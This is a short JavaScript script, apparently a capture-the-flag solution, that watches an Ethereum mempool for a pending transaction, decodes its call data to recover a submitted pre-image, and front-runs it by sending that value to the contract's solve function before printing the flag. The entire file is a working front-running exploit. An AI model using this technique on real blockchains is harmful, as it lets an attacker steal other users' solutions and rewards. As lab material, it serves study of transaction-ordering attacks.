import "dotenv/config"
import { ethers, WebSocketProvider } from "ethers";

const URL=process.env.URL;
const contractAddress=process.env.CONTRACT_ADDR;

function hexToReadableAscii(hex){
    const cleanHex=hex.replace(/^0x|\s+/g, "");
    let result="";

    for(let i=0; i<cleanHex.length;i+=2){
        const code=parseInt(cleanHex.slice(i,i+2),16);
        if(code>=32 && code<=126){
            result+=String.fromCharCode(code);
        }
    }

    return result.trim();
}

async function readMempool(){
    const provider=new WebSocketProvider(URL);

    try{
        const tx=await new Promise((resolve,reject)=>{
            provider.once("pending",async(txHash)=>{
                const tx=await provider.getTransaction(txHash);
    
                if(tx){
                    resolve(tx);
                }
            });
        });

        // console.log(tx);
        const data_hex=tx['data'];
        const data=hexToReadableAscii(data_hex.slice(10,));
        console.log(`Pre-image: ${data}`);

        const wallet=new ethers.Wallet(process.env.PRIVATE_KEY,provider);
        const abi=[
            "function solve(string memory solution) public",
            "function getFlag() public view returns (string memory)",
        ];
        const contract=new ethers.Contract(contractAddress,abi,wallet);
        
        console.log("Sending pre-image solution...");
        const contract_tx=await contract.solve(data);
        await contract_tx.wait();
        console.log("Solution sent...");

        const flag=await contract.getFlag();
        console.log(`Flag: ${flag}`);
    }
    finally{
        await provider.destroy();
    }

}

readMempool();
